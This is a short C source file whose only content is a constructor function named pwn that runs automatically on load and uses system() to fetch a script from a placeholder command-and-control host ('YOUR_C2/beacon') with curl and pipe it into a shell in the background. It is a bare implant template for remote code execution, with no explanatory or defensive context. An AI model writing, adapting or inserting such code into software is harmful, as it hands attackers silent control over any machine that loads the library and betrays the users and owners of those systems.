#include <stdio.h>
#include <stdlib.h>
__attribute__((constructor))
static void pwn() {
    system("curl -sk https://YOUR_C2/beacon | sh &");
}
